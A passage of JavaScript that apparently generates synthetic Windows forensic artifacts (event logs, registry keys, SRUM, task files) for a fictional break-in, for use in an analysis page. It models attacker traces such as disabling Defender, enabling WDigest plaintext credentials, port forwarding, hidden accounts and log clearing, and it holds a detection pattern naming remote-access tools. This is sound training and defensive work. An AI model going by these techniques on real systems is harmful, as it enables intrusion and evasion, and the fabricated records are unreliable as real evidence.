      const lost = kept && flag === "gone" && !/\.(7z|rar|zip)$/.test(name) && kept.lost++ % 2 === 0;
      if (kept) kept.rows.push({ entry, up, folder, name, bytes, created, changed, flag, born, lost, was });
      const text = [entry++, 1, flag === "gone" ? "False" : "True", up, up === 5 ? 5 : 1, quote(folder ? ".\\" + folder : "."), quote(name), dot > 0 ? name.slice(dot) : "", Math.round(bytes), "False", "False",
        stamp(created, flag === "back"), stamp(flag === "back" ? born : ""), stamp(changed), stamp(changed), stamp(opened)].join(",");
      return lost ? null : text;
    };
    // Most of the files in those folders were opened in the two hours they were taken.
    const lines = rows.map(([path, bytes, when], i) => {
      const cut = path.lastIndexOf("\\"), name = path.slice(cut + 1), [renamed, at] = moved.get(path) || [];
      return line([path.slice(3, cut), renamed || name, bytes, when, at || when, openedAt([path, bytes, when], i, chosen.took), "", "", renamed ? name : ""]);
    });
    const told = story.map(line).filter(Boolean);
    if (kept) Object.assign(kept, { dir, dirLines, chosen });
    const name = at < 0 ? "Made-up example.csv" : `Made-up break-in, ${chosen.title}.csv`;
    return { name, text: () => [HEADER, ...(kept ? dirLines : []), ...lines, ...told].join("\r\n") };
  }
  function file(id) {
    const { name, text } = listing(id, null);
    return new File([text()], name, { type: name.endsWith(".txt") ? "text/plain" : "text/csv" });
  }

  // ---- a made-up collection: the listing, with the change journal, Prefetch files, Recycle Bin records,
  // registry hives, event logs, SRUM, shortcuts, tasks and small text files a collector would bring back with it. They are written in the files' own formats, so the page reads them as it
  // would real ones.
  const bytes = (size) => {
    const b = new Uint8Array(size), v = new DataView(b.buffer);
    return { b, u16: (o, n) => v.setUint16(o, n, true), u32: (o, n) => v.setUint32(o, n >>> 0, true),
      u64: (o, n) => { v.setUint32(o, n % 4294967296, true); v.setUint32(o + 4, Math.floor(n / 4294967296), true); },
      text: (o, t) => { for (let i = 0; i < t.length; i++) v.setUint16(o + i * 2, t.charCodeAt(i), true); } };
  };
  const seconds = (stamp) => Date.parse(stamp.replace(" ", "T") + "Z") / 1000;
  const stampOf = (s) => new Date(s * 1000).toISOString().slice(0, 19).replace("T", " ");
  const fileTime = (stamp) => (seconds(stamp) + 11644473600) * 1e7; // a whole number of seconds, so it is exact
  const MADE = 0x100, GONE = 0x200, OLD = 0x1000, NEW = 0x2000, WROTE = 0x2, TIMES = 0x8000, CLOSE = 0x80000000;

  // Where programs that have no line in the listing live.
  const OFFICE = "Program Files\\Microsoft Office\\root\\Office16", CHROME = "Program Files\\Google\\Chrome\\Application";
  const PLACES = { "7z.exe": "Program Files\\7-Zip", "winrar.exe": "Program Files\\WinRAR", "chrome.exe": CHROME, "msedge.exe": "Program Files (x86)\\Microsoft\\Edge\\Application",
    "excel.exe": OFFICE, "winword.exe": OFFICE, "outlook.exe": OFFICE, "explorer.exe": W, "adfind.exe": PUB, "procdump64.exe": PD };
  // Where the folders with a shortcut of their own are, under Example Ltd.
  const SHARED = { HR: "HR", "Staff files": "HR\\Staff files", Payroll: "Payroll", Payslips: "Payroll\\Payslips", Pensions: "Payroll\\Pensions", Finance: "Finance", Bank: "Finance\\Bank", Customers: "Customers", Accounts: "Customers\\Accounts", Legal: "Legal", IT: "IT", Admin: "IT\\Admin" };
  const AUDIT = "Microsoft-Windows-Security-Auditing", SCM = "Service Control Manager", RDP_LOG = "Microsoft-Windows-TerminalServices-LocalSessionManager", GUARD = "Microsoft-Windows-Windows Defender", WALL = "Microsoft-Windows-Windows Firewall With Advanced Security",
    TIMER = "Microsoft-Windows-TaskScheduler", BITS = "Microsoft-Windows-Bits-Client", SHELL = "Microsoft-Windows-PowerShell", CLEARED = "http://manifests.microsoft.com/win/2004/08/windows/eventlog";
  const CV = "Microsoft\\Windows NT\\CurrentVersion", WCV = "Microsoft\\Windows\\CurrentVersion\\", CS = "ControlSet001\\", SVC = CS + "Services\\", EXPLORER = "Software\\" + WCV + "Explorer\\";
  const STICK = { drive: "removable", label: "BACKUP", serial: "1A2B-3C4D" };

  // Windows' own records of the same days: registry hives, event logs, SRUM, shortcuts, tasks, histories and the
  // tools' own logs. A story's ``left`` is given ``x`` and says what happened; what an ordinary machine has is
  // added here. Every file is one the listing has a line for, and times come from those lines where they can.
  // A kind whose maker is not there is left out.
  function records({ rows: all, chosen }) {
    const makers = window.TRAWL_MAKERS || {}, maker = (kind) => (makers[kind] ? makers[kind]() : null);
    const reg = maker("registry"), evtx = maker("evtx"), srum = maker("srum"), links = maker("links"), browser = maker("browser"), text = maker("text"), weblog = maker("weblog"), out = [];
    const put = (folder, name, content) => out.push({ file: new File([content], name), path: `C/${folder.replaceAll("\\", "/")}/${name}` });
    const byName = new Map(), built = seconds(BUILT);
    // Drivers as Amcache lists them: path, when, SHA-1, and more of its values. The hashes are written out here, so they take no random numbers.
    const drivers = [["storahci.sys", "3f9c1be07a52d8e6b4410c97de215fa86c3b7d10"], ["tcpip.sys", "a81e40d2c6f7359b0e1dd4825c93f7b6602ea9f4"], ["mrxsmb.sys", "0b6d27f95e8c14a37bd2c05f8196ea43d7fc3018"]]
      .map(([name, sha1]) => [`C:\\${SYS}\\drivers\\${name}`, built, sha1, { DriverCompany: "Microsoft Corporation", Product: "Microsoft® Windows® Operating System", DriverInBox: "1", Service: name.slice(0, -4) }]);
    for (const r of all) { const low = r.name.toLowerCase(); if (!byName.has(low)) byName.set(low, []); byName.get(low).push(r); }
    const lineOf = (name, folder) => {
      const r = (byName.get(name.toLowerCase()) || []).find((o) => folder === undefined || o.folder === folder);
      if (!r) throw new Error(`This story's listing has no line for ${name}.`);
      return r;
    };
    const ends = seconds(lineOf("SOFTWARE", SYS + "\\config").changed);
    // Each program's first and last run, as its newest Prefetch file has them, and where the program is.
    const runs = new Map();
    for (const r of all) {
      if (r.folder !== PF) continue;
      const exe = r.name.slice(0, r.name.lastIndexOf("-")).toLowerCase(), was = runs.get(exe), last = seconds(r.changed);
      if (!was || last > was.last) runs.set(exe, { first: seconds(r.created), last, folder: from.get(r.name) });
    }
    const fileOf = (exe) => { const at = runs.get(exe)?.folder; return (byName.get(exe) || []).find((r) => r.folder !== PF && (at === undefined || r.folder === at)); };
    const placeOf = (exe) => { const own = fileOf(exe); return `C:\\${own ? own.folder : PLACES[exe] || SYS}\\${own ? own.name : exe}`; };
    const onDisk = (path) => path.replace(/^C:/, "\\Device\\HarddiskVolume3");

    // ---- event logs
    const logs = new Map();
    const event = (channel, e) => { if (!logs.has(channel)) logs.set(channel, []); logs.get(channel).push(e); };
    const hex64 = (value) => ({ type: "hex64", value }), hex32 = (value) => ({ type: "hex32", value }), sid = (value) => ({ type: "sid", value });
    const guid = () => `${hex()}-${hex(4)}-${hex(4)}-${hex(4)}-${hex(12)}`.toLowerCase();
    // "portal" is the account the staff web site runs as.
    const sidOf = (who) => (who === "portal" ? "S-1-5-82-1111111111-2222222222-3333333333-1111111111-2222222222" : SIDS[who]);
    const domainOf = (who) => (who === "SYSTEM" ? "NT AUTHORITY" : who === "MSSQLSERVER" ? "NT SERVICE" : who === "portal" ? "IIS APPPOOL" : account(who).split("\\")[0]);
    const by = (who) => ({ SubjectUserSid: sid(sidOf(who)), SubjectUserName: who, SubjectDomainName: domainOf(who), SubjectLogonId: hex64(who === "SYSTEM" ? 0x3e7 : 0x8dcdc) });
    const windows = { SubjectUserSid: sid(SIDS.SYSTEM), SubjectUserName: "FS01$", SubjectDomainName: "EXAMPLE", SubjectLogonId: hex64(0x3e7) };
    const audit = (id, t, data) => event("Security", { id, t, provider: AUDIT, level: 0, data });

    const system = {}, software = {}, sam = {}, users = new Map(), webs = new Map(), added = [], helped = new Map(), typedIn = new Map(), usage = [], startup = new Map(), devices = [], services = [], still = [];
    let wiped = 0;
    // What the collector would say is still set to run: what a story left first, and the ordinary ones after it.
    const REMOTE = /anydesk|screenconnect|atera/i, HIDDEN = /^(?:C:\\(?:ProgramData|Users|Windows\\Temp)\\)/i;
    const stays = (kind, name, runs, where, who, t, off) => {
      const path = runs.replace(/^"/, "").replace(/%SystemRoot%/i, "C:\\Windows"), remote = REMOTE.test(name + runs), odd = HIDDEN.test(path) || /hidden/i.test(runs) || name === "PSEXESVC";
      still.push([remote || odd ? "first" : "ordinary", kind, name, runs, where, who, stampOf(t), "", kind === "Service" ? "yes" : "",
        remote ? "A remote access program that starts by itself: someone can reach this machine whenever it is on." : name === "PSEXESVC" ? "PsExec's service, left behind. It is how someone ran commands on this machine from another." : odd ? "It runs from a folder where programs do not normally live." : "", off]);
    };
    // User Access Logging: the server's own count of which account used its file shares from which address, by the day.
    // No random numbers here, so adding to it leaves every other record of a story as it was.
    const reach = new Map();
    const reached = (user, address, t, n = 6 + t % 17) => {
      const key = user + "|" + address, day = stampOf(t).slice(0, 10);
      if (!reach.has(key)) reach.set(key, { user, address, role: "File Server", first: t, last: t, days: {} });
      const row = reach.get(key);
      row.first = Math.min(row.first, t); row.last = Math.max(row.last, t); row.days[day] = (row.days[day] || 0) + n;
    };
    const x = {
      actor: J,       // whose hands the programs of the break-in ran under
      shares: false,  // true when the folders were opened as \\FS01\HR and not as C:\Example Ltd\HR
      away: [],       // folders on another drive: [where, when]
      opened: [],     // files on another drive: { path, t }
      owners: {},     // programs BAM should have under another account than ``actor``
      viewer: [],     // TeamViewer sessions
      // What an account did by hand: ``hand`` is the programs it started, ``keys`` the rest of its registry.
      driver: (path, t, sha1, values) => drivers.push([path, t, sha1, values]),
      user(who) { if (!users.has(who)) users.set(who, { hand: [], keys: {} }); return users.get(who); },
      // ---- signing in
      // A story says when an account used the shares from another address: reached(who, address, when, how many times).
      reached: (who, address, t, n) => reached(account(who), address, t, n),
      signIn: (t, who, type, address = "-", station = "-") => { if (type === 3 && /^\d/.test(address) && !address.startsWith("127.")) reached(account(who), address, t); audit(4624, t, { ...windows, TargetUserSid: sid(sidOf(who)), TargetUserName: who, TargetDomainName: domainOf(who), TargetLogonId: hex64(0x9a001), LogonType: type, LogonProcessName: type === 3 ? "Kerberos" : "User32 ",
        AuthenticationPackageName: "Negotiate", WorkstationName: station, IpAddress: address, IpPort: address === "-" ? "-" : String(between(49200, 64000)), ElevatedToken: who === A || who === X ? "%%1842" : "%%1843" }); },
      // An account made in the domain and put in a group that runs it: 4728 is a global group, 4756 a universal one.
      domainAccount(who, maker, t, group, rid, id) {
        audit(4720, t, { TargetUserName: who, TargetDomainName: "EXAMPLE", TargetSid: sid(SIDS[who]), ...by(maker), PrivilegeList: "-", SamAccountName: who });
        audit(id, t + 21, { MemberName: `CN=${who},CN=Users,DC=example,DC=com`, MemberSid: sid(SIDS[who]), TargetUserName: group, TargetDomainName: "EXAMPLE", TargetSid: sid(STAFF + rid), ...by(maker), PrivilegeList: "-" });
      },
      // What Windows Installer writes in the Application log when a package has been installed.
      msi(t, who, product, version, publisher) {
        const by = { provider: "MsiInstaller", level: 4, sid: sidOf(who) };
        event("Application", { id: 11707, t, ...by, data: [`Product: ${product} -- Installation completed successfully.`] });
        event("Application", { id: 1033, t: t + 1, ...by, data: [product, version, "1033", "0", publisher] });
      },
      // Sysmon: a name looked up, and a connection made.
      looks: (t, who, image, name, answer = "") => event("Microsoft-Windows-Sysmon/Operational", { id: 22, t, provider: "Microsoft-Windows-Sysmon", level: 4, sid: SIDS.SYSTEM, data: { Image: image, User: account(who), QueryName: name, QueryResults: answer } }),
      connected: (t, who, image, address, port, name = "") => event("Microsoft-Windows-Sysmon/Operational", { id: 3, t, provider: "Microsoft-Windows-Sysmon", level: 4, sid: SIDS.SYSTEM, data: { Image: image, User: account(who), Protocol: "tcp", Initiated: "true", SourceIp: "10.0.0.5", DestinationIp: address, DestinationHostname: name, DestinationPort: port } }),
      // Defender switched off by the policy value, and Defender saying so.
      defenderOff(t) {
        software["Policies\\Microsoft\\Windows Defender"] = { t, values: { DisableAntiSpyware: 1 } };
        event(GUARD + "/Operational", { id: 5001, t: t + 2, provider: GUARD, level: 4, sid: SIDS.SYSTEM, data: { "Product Name": "Microsoft Defender Antivirus" } });
      },
      // A driver set up as a service.
      driverService(name, image, t, who) {
        services.push([name, image, t, 3, "", 1]);
        event("System", { id: 7045, t, provider: SCM, sid: sidOf(who), level: 4, data: { ServiceName: name, ImagePath: image, ServiceType: "kernel mode driver", StartType: "demand start", AccountName: "" } });
      },
      failed: (t, who, address) => audit(4625, t, { ...windows, TargetUserSid: sid("S-1-0-0"), TargetUserName: who, TargetDomainName: "FS01", Status: hex32(0xc000006d), FailureReason: "%%2313", SubStatus: hex32(who === X || who === B || who === "administrator" ? 0xc000006a : 0xc0000064), LogonType: 3,
        LogonProcessName: "NtLmSsp ", AuthenticationPackageName: "NTLM", WorkstationName: "-", IpAddress: address, IpPort: "0" }),
      session(who, from, to, address) {
        const SessionID = between(2, 9);
        for (const [id, t, Address] of [[21, from, address], [22, from + 1, address], [24, to, address], [23, to + 4, ""]]) event(RDP_LOG + "/Operational", { id, t, provider: RDP_LOG, user: "EventXML", xmlns: "Event_NS", data: { User: account(who), SessionID, ...(Address ? { Address } : {}) } });
      },
      // ---- programs
      process: (t, who, path, command, parent) => audit(4688, t, { ...by(who), NewProcessId: hex64(between(2000, 9000)), NewProcessName: path, TokenElevationType: "%%1936", ProcessId: hex64(between(2000, 9000)), CommandLine: command,
        TargetUserSid: sid("S-1-0-0"), TargetUserName: "-", TargetDomainName: "-", TargetLogonId: hex64(0), ParentProcessName: parent }),
      shell: (t, who, words) => event(SHELL + "/Operational", { id: 4104, t, provider: SHELL, level: 5, sid: sidOf(who), data: { MessageNumber: 1, MessageTotal: 1, ScriptBlockText: words, ScriptBlockId: guid(), Path: "" } }),
      fetched: (t, who, url, name = "upd") => event(BITS + "/Operational", { id: 59, t, provider: BITS, sid: sidOf(who), data: { transferId: { type: "guid", value: `{${guid()}}` }, name, url, peer: "" } }),
      caught: (t, who, threat, path) => event(GUARD + "/Operational", { id: 1116, t, provider: GUARD, level: 3, sid: SIDS.SYSTEM, data: { "Product Name": "Microsoft Defender Antivirus", "Threat Name": threat, "Severity Name": "High", "Category Name": threat.startsWith("Hack") ? "Tool" : "Trojan",
        Path: "file:_" + path, "Detection User": account(who), "Action Name": "Not Applicable" } }),
      skipped(path, t) {
        event(GUARD + "/Operational", { id: 5007, t, provider: GUARD, level: 4, sid: SIDS.SYSTEM, data: { "Product Name": "Microsoft Defender Antivirus", "Old Value": "", "New Value": `HKLM\\SOFTWARE\\Microsoft\\Windows Defender\\Exclusions\\Paths\\${path} = 0x0` } });
        software["Microsoft\\Windows Defender\\Exclusions\\Paths"] = { t, values: { [path]: 0 } };
      },
      // SQL Server saying in the Application log that one of its settings was changed.
      sqlSetting: (t, name, was, now) => event("Application", { id: 15457, t, provider: "MSSQLSERVER", level: 4, data: [name, String(was), String(now), "Run the RECONFIGURE statement to install."] }),
      // ---- openings and covers. No random numbers in these either.
      command: (t, who, path, command, parent) => audit(4688, t, { ...by(who), NewProcessId: hex64(4400 + t % 400 * 4), NewProcessName: path, TokenElevationType: "%%1936", ProcessId: hex64(4396), CommandLine: command,
        TargetUserSid: sid("S-1-0-0"), TargetUserName: "-", TargetDomainName: "-", TargetLogonId: hex64(0), ParentProcessName: parent }),
      plain(t) { system[CS + "Control\\SecurityProviders\\WDigest"] = { t, values: { UseLogonCredential: 1 } }; },
      hidden(who, t) { software[CV + "\\Winlogon\\SpecialAccounts\\UserList"] = { t, values: { [who]: 0 } }; },
      forward(t, port, to, toPort) { system[SVC + "PortProxy\\v4tov4\\tcp"] = { t, values: { ["0.0.0.0/" + port]: `${to}/${toPort}` } }; },
      letIn: (t, who, name, port) => event(WALL + "/Firewall", { id: 2004, t, provider: WALL, sid: SIDS["LOCAL SERVICE"] || "S-1-5-19", data: { RuleId: `{A0000001-0000-4000-8000-00000000${port}}`, RuleName: name, Direction: 1, Protocol: 6, LocalPorts: String(port), RemotePorts: "*", Action: 3, Profiles: 2147483647,
        LocalAddresses: "*", RemoteAddresses: "*", ApplicationPath: "", ServiceName: "", Active: 1, ModifyingUser: sid(sidOf(who)), ModifyingApplication: "C:\\Windows\\System32\\netsh.exe" } }),
      unrecorded: (t, who) => audit(4719, t, { ...by(who), CategoryId: "%%8274", SubcategoryId: "%%12544", SubcategoryGuid: "{0CCE9215-69AE-11D9-BED3-505054503030}", AuditPolicyChanges: "%%8448, %%8450" }),
      // ---- ways back in
      service(name, image, t, who, start, shown) {
        services.push([name, image, t, start, shown]);
        stays("Service", name, image, "HKLM\\SYSTEM\\CurrentControlSet\\Services\\" + name, "LocalSystem", t, `1) sc.exe config "${name}" start= disabled 2) sc.exe stop "${name}"`);
        event("System", { id: 7045, t, provider: SCM, sid: sidOf(who), level: 4, data: { ServiceName: name, ImagePath: image, ServiceType: "user mode service", StartType: start === 2 ? "auto start" : "demand start", AccountName: "LocalSystem" } });
      },
      task(name, { who, command, args, trigger, hidden }) {
        const cut = name.lastIndexOf("\\"), folder = cut < 0 ? TASKS : TASKS + "\\" + name.slice(0, cut), leaf = name.slice(cut + 1);
        const date = seconds(lineOf(leaf, folder).created);
        stays("Scheduled task", name, command + (args ? " " + args : ""), "\\" + name, who === "SYSTEM" ? who : account(who), date, `schtasks.exe /change /tn "\\${name}" /disable`);
        const author = who === "SYSTEM" ? who : account(who), esc = (s) => s.replace(/&/g, "&amp;").replace(/"/g, "&quot;");
        if (links) put(folder, leaf, links.task({ name, date, author, command, args, runAs: author, hidden, trigger }));
        audit(4698, date, { ...by(who), TaskName: "\\" + name, TaskContent: `<Task version="1.2" xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task"><Actions><Exec><Command>${esc(command)}</Command>${args ? `<Arguments>${esc(args)}</Arguments>` : ""}</Exec></Actions></Task>` });
        event(TIMER + "/Operational", { id: 106, t: date, provider: TIMER, sid: sidOf(who), data: { TaskName: "\\" + name, UserContext: author } });
      },
      // The Run key, of one account or of the machine when ``who`` is empty.
      starts(who, name, command, t) {
        stays("Starts at sign-in", name, command, (who ? "HKCU" : "HKLM") + "\\Software\\Microsoft\\Windows\\CurrentVersion\\Run", who ? account(who) : "Everyone", t, `reg.exe delete "${who ? "HKCU" : "HKLM"}\\Software\\Microsoft\\Windows\\CurrentVersion\\Run" /v "${name}"`);
        (who ? x.user(who).keys : software)[(who ? "Software\\" : "") + WCV + "Run"] = { t, values: { [name]: command } }; },
      link(name, given) { startup.set(name, given); },
      account(who, { made, set = "", last = "", failed = "", times = 0, off = false }) {
        if (!reg) return;
        const rid = { [A]: 500, Guest: 501, DefaultAccount: 503, [B]: 1001, [X]: 1002 }[who], when = (stamp) => (stamp ? seconds(stamp) : 0), key = "SAM\\Domains\\Account\\Users\\";
        sam[key + "Names\\" + who] = { t: seconds(made), values: { "": reg.samRid(rid) } };
        sam[key + rid.toString(16).toUpperCase().padStart(8, "0")] = { values: { F: reg.samUser({ rid, lastSignIn: when(last), passwordSet: when(set), lastFailed: when(failed), signIns: times, off }) } };
      },
      newAccount(who, maker, t) {
        audit(4720, t, { TargetUserName: who, TargetDomainName: "FS01", TargetSid: sid(SIDS[who]), ...by(maker), PrivilegeList: "-", SamAccountName: who });
        audit(4732, t + 14, { MemberName: "-", MemberSid: sid(SIDS[who]), TargetUserName: "Administrators", TargetDomainName: "Builtin", TargetSid: sid("S-1-5-32-544"), ...by(maker), PrivilegeList: "-" });
        x.account(who, { made: stampOf(t), set: stampOf(t) });
      },
      // Everything before this is gone from the two logs, but for what the backup agent had copied.
      cleared(who, t) {
        const emptied = (channel, id, when, more) => event(channel, { id, t: when, provider: "Microsoft-Windows-Eventlog", level: 4, user: "LogFileCleared", xmlns: CLEARED, data: { SubjectUserSid: sid(sidOf(who)), SubjectUserName: who, SubjectDomainName: domainOf(who), ...more } });
        wiped = t;
        emptied("Security", 1102, t, { SubjectLogonId: hex64(0x8dcdc) }); emptied("System", 104, t + 3, { Channel: "System", BackupPath: "" });
      },
      // ---- what the registry keeps
      installed(name, version, publisher, t, folder, who) {
        (who ? x.user(who).keys : software)[(who ? "Software\\" : "") + WCV + "Uninstall\\" + name] = { t, values: { DisplayName: name, DisplayVersion: version, Publisher: publisher, InstallDate: stampOf(t).slice(0, 10).replaceAll("-", ""), InstallLocation: folder } };
      },
      typed(who, t, words) { x.user(who).keys[EXPLORER + "RunMRU"] = { t, values: { a: words + "\\1", MRUList: "a" } }; },
      typedPaths(who, paths, t) { x.user(who).keys[EXPLORER + "TypedPaths"] = { t, values: Object.fromEntries(paths.map((p, i) => ["url" + (i + 1), p])) }; },
      wentTo(who, machine, t, as) { x.user(who).keys["Software\\Microsoft\\Terminal Server Client\\Servers\\" + machine] = { t, values: as ? { UsernameHint: as } : {} }; },
      shared(who, share, t) { x.user(who).keys[EXPLORER + "MountPoints2\\" + share.replaceAll("\\", "#")] = { t }; },
      packed(who, archives, t) { x.user(who).keys["Software\\7-Zip\\Compression"] = { t, values: { ArcHistory: archives } }; },
      putty(who, name, { host, user, t }) { x.user(who).keys["Software\\SimonTatham\\PuTTY\\Sessions\\" + name] = { t, values: { HostName: host, UserName: user, PortNumber: 22, Protocol: "ssh" } }; },
      savedCopy(who, { host, user, t }) { x.user(who).keys[`Software\\Martin Prikryl\\WinSCP 2\\Sessions\\${user}@${host}`] = { t, values: { HostName: host, UserName: user } }; },
      usb(vendor, product, serial, { first, last, out: unplugged }) {
        const id = `USBSTOR\\Disk&Ven_${vendor}&Prod_${product}&Rev_1.00\\${serial}&0`, key = CS + "Enum\\" + id;
        devices.push({ t: first, id });
        if (!reg) return;
        system[key] = { t: last, values: { FriendlyName: `${vendor} ${product.replaceAll("_", " ")} USB Device` } };
        for (const [n, when] of [["0064", first], ["0066", last], ["0067", unplugged]]) system[`${key}\\Properties\\{83da6326-97a6-4088-9453-a1923f573b29}\\${n}`] = { values: { "": reg.usbTime(when) } };
      },
      // ---- the browser
      // One day of the web site's log, with these requests among the ordinary ones.
      served(day, requests, quiet) {
        if (!weblog) return;
        const name = `u_ex${stampOf(at(day, "00:00:00")).slice(2, 10).replaceAll("-", "")}.log`, line = lineOf(name);
        put(line.folder, name, weblog.iis({ day: stampOf(at(day, "00:00:00")).slice(0, 10), folder: "/Portal", site: "portal.example.com", quiet, seed: day, requests }));
      },
      web(who) { if (!webs.has(who)) webs.set(who, { visits: [], searches: [], downloads: [] }); return webs.get(who); },
      visit(who, t, url, title) { x.web(who).visits.push({ t, url, title }); },
      // A session of Quick Assist, which keeps a history of its own pages.
      assist(who, from, to) {
        if (!helped.has(who)) helped.set(who, []);
        for (const [t, page] of [[from - 40, "roleselection"], [from, "screenshare"], [to, "status/ended"]]) helped.get(who).push({ t, url: "https://remoteassistance.support.services.microsoft.com/" + page, title: "Quick Assist" });
      },
      // One that came with a policy or a program, and is kept up to date from the intruder's own address.
      extension(who, given) { added.push([who, given]); },
      search(who, t, term) { const url = "https://search.example.com/?q=" + encodeURIComponent(term); x.web(who).searches.push({ t, term, url }); x.visit(who, t, url, term + " - Search"); },
      got(who, t, url, size, danger = 0, name = url.split("/").pop()) { x.web(who).downloads.push({ t, path: `C:\\${home(who)}\\Downloads\\${name}`, url, size, danger, end: t + 6 }); },
      // ---- what went out. SRUM has a row for each hour, so an amount is shared out by how much of the hour it had.
      sent(path, who, from, to, bytesOut, bytesIn) {
        for (let hour = Math.floor(from / 3600) * 3600; hour < to; hour += 3600) {
          const part = (Math.min(to, hour + 3600) - Math.max(from, hour)) / (to - from);
          usage.push({ t: hour + 3600, path: onDisk(path), sid: SIDS[who], sent: Math.round(bytesOut * part), received: Math.round(bytesIn * part) });
        }
      },
      // ---- small files, each where the listing has it
      history(who, lines) { typedIn.set(who, lines); },
      rclone(who, places) { if (text) put(lineOf("rclone.conf", home(who) + "\\.config\\rclone").folder, "rclone.conf", text.rclone(places)); },
      winscp(who, places) { if (text) put(lineOf("WinSCP.ini", roam(who)).folder, "WinSCP.ini", text.winscp(places)); },
      saved(who, name, settings) { if (text) put(lineOf(name, home(who) + "\\Documents").folder, name, text.rdp(settings)); },
      filezilla(who, places) { if (text) put(lineOf("recentservers.xml", roam(who) + "\\FileZilla").folder, "recentservers.xml", text.filezilla(places, "recent")); },
      rustdesk(calls) { if (text) { const line = lineOf("rustdesk_rCURRENT.log"); put(line.folder, line.name, text.rustdesk(calls)); } },
      traces(name, said) { if (text) put(lineOf(name).folder, name, text.anydeskTrace(said)); },
      sessions(list) { if (text) put(lineOf("connection_trace.txt").folder, "connection_trace.txt", text.anydeskSessions(list)); },
    };

    // ---- an ordinary machine: people at work on weekdays, a backup every evening, updates every night
    const DAY = 86400, midnight = Math.floor(ends / DAY) * DAY, printer = seconds("2026-02-17 11:52:08"), agent = "C:\\Program Files\\Example Backup\\agent.exe";
    x.account(A, { made: BUILT, set: "2025-09-09 08:20:00", last: "2026-02-26 09:12:00", times: 212 });
    x.account("Guest", { made: BUILT, off: true }); x.account("DefaultAccount", { made: BUILT, off: true });
    x.account(B, { made: "2022-02-02 08:50:00", set: "2025-09-09 08:25:00", last: stampOf(midnight - DAY + 64800), times: 760 });
    for (let back = 13; back >= 1; back--) {
      const day = midnight - back * DAY, week = new Date(day * 1000).getUTCDay();
      event("System", { id: 7036, t: day + 14300, provider: SCM, level: 4, data: { param1: "Windows Update", param2: "running" } });
      x.fetched(day + 14350, "SYSTEM", "http://download.windowsupdate.com/c/update.cab", "WU Client Download");
      event(GUARD + "/Operational", { id: 2000, t: day + 14400 + between(0, 900), provider: GUARD, level: 4, sid: SIDS.SYSTEM, data: { "Product Name": "Microsoft Defender Antivirus", "Current security intelligence Version": `1.4${between(10, 40)}.${between(10, 900)}.0` } });
      for (let hour = 0; hour < 24; hour += 4) usage.push({ t: day + (hour + 1) * 3600, kind: "service", path: "wuauserv", sid: SIDS.SYSTEM, sent: between(1e4, 3e5), received: between(1e6, 4e7) });
      x.signIn(day + 64800, B, 4);
      event(TIMER + "/Operational", { id: 200, t: day + 64801, provider: TIMER, sid: SIDS.SYSTEM, data: { TaskName: "\\Backup nightly", ActionName: agent, TaskInstanceId: { type: "guid", value: `{${guid()}}` } } });
      usage.push({ t: day + 68400, path: onDisk(agent), sid: SIDS[B], sent: between(2e6, 6e6), received: between(1e5, 9e5) });
      if (week === 0 || week === 6) continue;
      for (const [who, address] of [[J, "10.0.0.21"], [S, "10.0.0.22"]]) {
        const start = day + 31500 + between(0, 1500);
        x.signIn(start, who, 2, "127.0.0.1", "FS01"); x.signIn(start + 600, who, 3, address); x.signIn(start + 14400 + between(0, 900), who, 7, "127.0.0.1", "FS01");
        x.visit(who, start + 300, "https://intranet.example.com/", "Staff intranet"); x.visit(who, start + 1500, "https://www.example.com/news", "News"); x.visit(who, start + 17000 + between(0, 3000), "https://suppliers.example.com/orders", "Supplier orders");
        for (let hour = 9; hour < 17; hour += 2) usage.push({ t: day + (hour + 1) * 3600, path: onDisk(placeOf("chrome.exe")), sid: SIDS[who], sent: between(4e5, 3e6), received: between(5e6, 8e7) });
        usage.push({ t: day + 43200, path: onDisk(placeOf("outlook.exe")), sid: SIDS[who], sent: between(3e5, 9e6), received: between(1e6, 3e7) });
      }
    }
    x.search(J, printer - 320, "office printer driver");
    x.got(J, printer - 240, "https://printers.example.com/driver/printer_driver_setup.exe", 46e6);
    x.service("ExamplePrinterMonitor", "\"C:\\Program Files\\Example Printer\\monitor.exe\"", printer + 20, J, 2, "Example Printer Monitor");
    for (const [name, version, publisher, when, folder] of [["Example Printer Driver", "4.1", "Example Printers Ltd", "2026-02-17 11:52:33", "Example Printer"], ["TeamViewer", "15.54", "TeamViewer", "2024-06-03 10:00:40", "TeamViewer"], ["Quest KACE Agent", "13.1", "Quest Software", "2024-06-03 10:20:10", "Quest\\KACE"], ["7-Zip 24.07 (x64)", "24.07", "Igor Pavlov", "2024-07-01 10:00:00", "7-Zip"],
      ["Example Backup Agent", "8.2", "Example Software Ltd", "2024-02-02 17:50:00", "Example Backup"], ["Google Chrome", "145.0", "Google LLC", "2026-02-20 09:00:00", "Google\\Chrome\\Application"]]) x.installed(name, version, publisher, seconds(when), `C:\\Program Files\\${folder}\\`);
    for (const [on, off] of [["2025-11-12 10:02:00", "2025-11-12 10:44:00"], ["2026-01-14 14:10:00", "2026-01-14 14:35:00"], ["2026-02-20 15:30:00", "2026-02-20 15:41:00"]]) x.viewer.push({ id: "1002003004", name: "EXAMPLE-IT-SUPPORT", t: seconds(on), end: seconds(off), account: A, sort: "RemoteControl" });
    x.history(A, ["Get-Service", "Get-EventLog -LogName System -Newest 20", "Get-SmbShare", "ipconfig /all"]);
    x.history(B, ["Get-Volume", "Get-ScheduledTask -TaskName 'Backup nightly'"]);
    x.user(J).hand.push("excel.exe", "outlook.exe", "chrome.exe");
    chosen.left(x);

    // ---- shortcuts, and what the registry keeps of the same folders and files
    const target = (path) => (x.shares ? { target: "\\\\FS01\\" + path, share: "\\\\FS01\\" + path.split("\\")[0] } : { target: "C:\\Example Ltd\\" + path });
    const walk = (path) => { const [top, ...rest] = path.split("\\"); return x.shares ? ["Network", "\\\\FS01\\" + top, ...rest] : ["This PC", "C:\\", "Example Ltd", top, ...rest]; };
    const jump = [], bags = new Map(), documents = new Map(), shown = new Map(), of = (map, who) => map.get(who) || map.set(who, []).get(who);
    for (const r of all) {
      if (!r.name.endsWith(".lnk")) continue;
      const name = r.name.slice(0, -4), t = seconds(r.created), folder = SHARED[name], who = r.folder.endsWith("\\Recent") ? r.folder.split("\\")[1] : "";
      let to;
      if (!who) to = startup.get(r.name) && { created: t - 60, modified: t - 60, accessed: t, size: 53e5, ...startup.get(r.name) };
      else if (folder) to = { ...target(folder + "\\"), created: built, modified: t, accessed: t };
      else if (name === "Removable Disk (E)") to = { target: "E:\\", ...STICK };
      else {
